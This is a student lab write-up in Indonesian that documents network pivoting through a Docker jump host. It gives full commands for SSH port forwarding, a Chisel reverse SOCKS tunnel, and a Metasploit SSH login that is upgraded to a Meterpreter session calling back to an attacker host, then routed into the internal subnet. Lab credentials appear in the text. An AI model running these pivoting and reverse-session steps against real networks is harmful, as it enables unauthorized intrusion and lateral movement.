# Diagram Jaringan & Dokumentasi Pivot — Bab 13

## Info Engagement Lab
- **Tanggal**: 4 Desember 2026
- **Tools yang dipakai**: Kali Linux, Docker Compose, OpenSSH, SSH, curl, Proxychains-ng 4.17, Nmap 7.991, Chisel 1.9.1, dan Metasploit Framework.

---

## Topologi: SEBELUM Pivot

Konfigurasi jaringan aktual pada praktikum menggunakan dua subnet Docker:

```text
[Kali Linux / Attacker]
        |
        | SSH melalui localhost:2224
        | Docker port mapping
        |
        v
[dmz-jumphost]
  DMZ      : 172.24.13.10
  Internal : 172.25.13.10
        |
        | Internal Network
        |
        v
[internal-target]
  IP : 172.25.13.20
  Port HTTP : 80
```

**Verifikasi Segmentasi Awal:**
- `ping 172.24.13.10` → Belum ada bukti hasil ping pada dokumentasi foto.
- `ping 172.25.13.20` → Belum ada bukti hasil ping langsung pada dokumentasi foto.
- `curl http://172.25.13.20` → Akses langsung belum terverifikasi. Akses melalui pivot berhasil dibuktikan pada tahap selanjutnya.

**Konfigurasi IP berdasarkan Docker:**
- dmz-jumphost DMZ: `172.24.13.10`
- dmz-jumphost Internal: `172.25.13.10`
- internal-target: `172.25.13.20`

**Dokumentasi:**  
<img width="1380" height="256" alt="image" src="https://github.com/user-attachments/assets/4b5dc7d2-86e6-4401-872a-dc1f3785ec68" />

---

## Teknik 1: SSH Local Port Forwarding

**Command yang dijalankan:**

```bash
ssh -L 8888:172.25.13.20:80 -p 2224 pivotuser@127.0.0.1 -N
```

Password SSH: `pivot123`

**Diagram aliran traffic:**

```text
[Kali Linux]
localhost:8888
       |
       | SSH Tunnel
       v
[dmz-jumphost]
172.24.13.10
       |
       | Forward ke jaringan internal
       v
[internal-target]
172.25.13.20:80
```

**Verifikasi berhasil:**
- `curl http://localhost:8888` → Berhasil menampilkan halaman web internal.
- Konten yang didapat:
  - Judul: `Internal Server`
  - Header: `Server Internal - Bab 13 Pivoting Lab`
  - Pesan: `Jika kamu bisa melihat halaman ini, pivot kamu BERHASIL!`

**Kesimpulan:**  
SSH Local Port Forwarding berhasil digunakan untuk mengakses layanan HTTP pada internal-target melalui jump host. Kali mengakses layanan tersebut melalui port lokal 8888 tanpa harus terhubung langsung ke jaringan internal.

**Dokumentasi:**  
<img width="805" height="400" alt="image" src="https://github.com/user-attachments/assets/4295329f-90a1-44fb-9eee-b5b1ccf5ea88" />

---

## Teknik 2: SSH Dynamic Forwarding (SOCKS Proxy)

**Command yang dijalankan:**

```bash
ssh -D 1080 -p 2224 pivotuser@127.0.0.1 -N
```

Konfigurasi Proxychains pada `/etc/proxychains4.conf`:

```text
[ProxyList]
socks5 127.0.0.1 1080
```

**Diagram aliran traffic:**

```text
[Kali Linux]
      |
      v
[Proxychains]
      |
      v
[SOCKS5 Proxy :1080]
      |
      | SSH Tunnel
      v
[dmz-jumphost]
      |
      v
[Internal Network]
172.25.13.0/24
      |
      v
[internal-target]
172.25.13.20
```

**Verifikasi berhasil:**

1. Perintah Nmap:

```bash
proxychains4 nmap -sT -Pn -p 22,80,8080 172.25.13.20
```

Hasil:
- Host `172.25.13.20` berhasil dijangkau.
- Port `22/tcp` open (SSH).
- Port `80/tcp` open (HTTP).
- Port `8080/tcp` closed (HTTP-Proxy).

2. Perintah curl:

```bash
proxychains4 curl http://172.25.13.20
```

Hasil:
- Berhasil menampilkan halaman HTML internal.
- Halaman menunjukkan `Server Internal - Bab 13 Pivoting Lab`.

**Kesimpulan:**  
SSH Dynamic Forwarding berhasil membuat SOCKS5 proxy sehingga aplikasi seperti curl dan Nmap dapat mengakses berbagai layanan pada jaringan internal melalui jump host.

**Dokumentasi:**  
<img width="1314" height="637" alt="image" src="https://github.com/user-attachments/assets/83354202-4d54-418e-9253-4575c64881ef" />

---

## Teknik 3: Chisel HTTP Tunnel

**Command server (di Kali):**

```bash
chisel server --port 9001 --reverse
```

**Command client (di jump host):**

```bash
chisel client 172.24.13.1:9001 R:1081:socks
```

Koneksi Chisel berhasil dibuat dengan pesan:

```text
client: Connecting to ws://172.24.13.1:9001
client: Connected
```

**Verifikasi akses melalui SOCKS Chisel:**

```bash
curl --proxy socks5h://127.0.0.1:1081 http://172.25.13.20
```

Hasil:
- Berhasil menampilkan halaman web internal.
- Halaman menunjukkan `Server Internal - Bab 13 Pivoting Lab`.

**Verifikasi Nmap:**

```bash
proxychains4 -f /tmp/proxychains-chisel.conf nmap -sT -Pn -p 22,80 172.25.13.20
```

Hasil:
- `22/tcp open ssh`
- `80/tcp open http`

**Diagram aliran traffic:**

```text
[Kali Linux]
Chisel Server :9001
       |
       | WebSocket / HTTP tunnel
       v
[dmz-jumphost]
Chisel Client
       |
       | Reverse SOCKS :1081
       v
[Internal Network]
       |
       v
[internal-target]
172.25.13.20
```

**Perbedaan dengan SSH tunnel dari perspektif network monitoring:**

| Karakteristik | SSH Tunnel | Chisel HTTP Tunnel |
|---|---|---|
| Protokol | SSH | WebSocket di atas HTTP |
| Port pada praktikum | 2224 (mapping ke SSH 22) | 9001 |
| Pola traffic | SSH | HTTP/WebSocket |
| Deteksi oleh monitoring | Dapat dikenali dari karakteristik SSH | Dapat menyerupai traffic web, tetapi tetap bisa dideteksi melalui inspeksi traffic |

**Kesimpulan:**  
Chisel berhasil membangun reverse SOCKS tunnel dari jump host ke Kali. Dengan demikian, Kali dapat mengakses internal-target melalui proxy SOCKS pada port 1081.

**Dokumentasi:**

<img width="1033" height="756" alt="image" src="https://github.com/user-attachments/assets/5d0e8869-dd07-4c18-986d-5b6c90dd55da" />

<img width="796" height="409" alt="image" src="https://github.com/user-attachments/assets/80a53f00-b902-4338-8415-89c2c541cc9c" />

<img width="850" height="336" alt="image" src="https://github.com/user-attachments/assets/8deeba83-790a-4410-9fd7-4983b1858aca" />


---

## Metasploit Autoroute

**Proses yang dilakukan:**

Pertama, mencari modul SSH Login:

```text
search ssh_login
use auxiliary/scanner/ssh/ssh_login
```

Konfigurasi:

```text
set RHOSTS 127.0.0.1
set RPORT 2224
set USERNAME pivotuser
set PASSWORD pivot123
set CreateSession true
run
```

Hasil:
- SSH login berhasil.
- Session 1 berhasil dibuka dengan tipe `shell linux`.

Selanjutnya, melakukan upgrade session menjadi Meterpreter:

```text
search shell_to_meterpreter
use post/multi/manage/shell_to_meterpreter
set SESSION 1
set LHOST 172.24.13.1
set LPORT 4433
run
```

Hasil:
- Meterpreter session 2 berhasil dibuka.
- Session 2 terhubung ke `dmz-jumphost`.

**Perintah Metasploit Autoroute:**

```text
use post/multi/manage/autoroute
set SESSION 2
set SUBNET 172.25.13.0
set NETMASK 255.255.255.0
run
```

**Verifikasi routing:**

```text
route
```

Hasil routing:

| Subnet | Netmask | Gateway |
|---|---|---|
| 172.24.13.0 | 255.255.255.0 | Session 2 |
| 172.25.13.0 | 255.255.255.0 | Session 2 |

**Scan via Metasploit routing:**

SOCKS proxy Metasploit digunakan pada port 1080, kemudian Nmap dijalankan melalui Proxychains:

```bash
proxychains4 -f /tmp/proxychains-msf.conf nmap -sT -Pn -p 22,80 172.25.13.20
```

Hasil:
- Host `172.25.13.20` berhasil dijangkau.
- `22/tcp open ssh`
- `80/tcp open http`

**Kesimpulan:**  
Metasploit berhasil mendapatkan akses SSH ke jump host, mengubah shell session menjadi Meterpreter, dan menambahkan route menuju jaringan internal menggunakan modul Autoroute. Pengujian melalui SOCKS proxy membuktikan bahwa layanan SSH dan HTTP pada internal-target dapat dijangkau.

**Dokumentasi:**

<img width="1090" height="382" alt="image" src="https://github.com/user-attachments/assets/df84fe8f-08ce-4bda-be55-d4f45e8a54e3" />

<img width="1600" height="220" alt="image" src="https://github.com/user-attachments/assets/2ca8050d-bcd2-4e23-be3e-0ba58ce8bb43" />

<img width="1099" height="274" alt="image" src="https://github.com/user-attachments/assets/e54fc99c-64db-48b1-90b2-bd46f4768d33" />

<img width="961" height="303" alt="image" src="https://github.com/user-attachments/assets/0cbec6a2-e73f-46a1-9b4e-c7b9a3693d86" />

<img width="862" height="276" alt="image" src="https://github.com/user-attachments/assets/d908d788-5cc9-44ac-89f0-366f16b7a00c" />

---

## Refleksi

**Teknik mana yang paling mudah dideteksi oleh blue team? Kenapa?**

SSH Tunnel relatif mudah dideteksi karena menggunakan protokol SSH yang memiliki karakteristik traffic tersendiri. Blue team dapat mengidentifikasi koneksi SSH yang tidak biasa, misalnya koneksi menuju host atau port yang tidak umum, serta aktivitas forwarding yang mencurigakan.

**Teknik mana yang paling stealthy? Trade-off apa yang perlu dibayar?**

Chisel berpotensi lebih sulit dikenali oleh monitoring sederhana karena menggunakan WebSocket di atas HTTP. Namun, Chisel tidak otomatis stealthy. Traffic pada port 9001 masih dapat dianalisis melalui inspeksi protokol, pola koneksi, dan perilaku jaringan.

Trade-off-nya adalah membutuhkan binary Chisel pada kedua sisi, konfigurasi server-client, serta koneksi jaringan yang mengizinkan komunikasi ke server Chisel.

**Dalam engagement nyata, kapan kamu akan memilih Chisel dibanding SSH Tunnel?**

Chisel dapat dipilih ketika SSH forwarding tidak tersedia atau ketika komunikasi HTTP/WebSocket lebih sesuai dengan kondisi jaringan dan aturan engagement. SSH Tunnel lebih praktis apabila akses SSH sudah tersedia dan diperbolehkan.

Pemilihan teknik tetap harus mempertimbangkan scope, izin pengujian, kebutuhan komunikasi, dan kemungkinan deteksi oleh sistem monitoring.
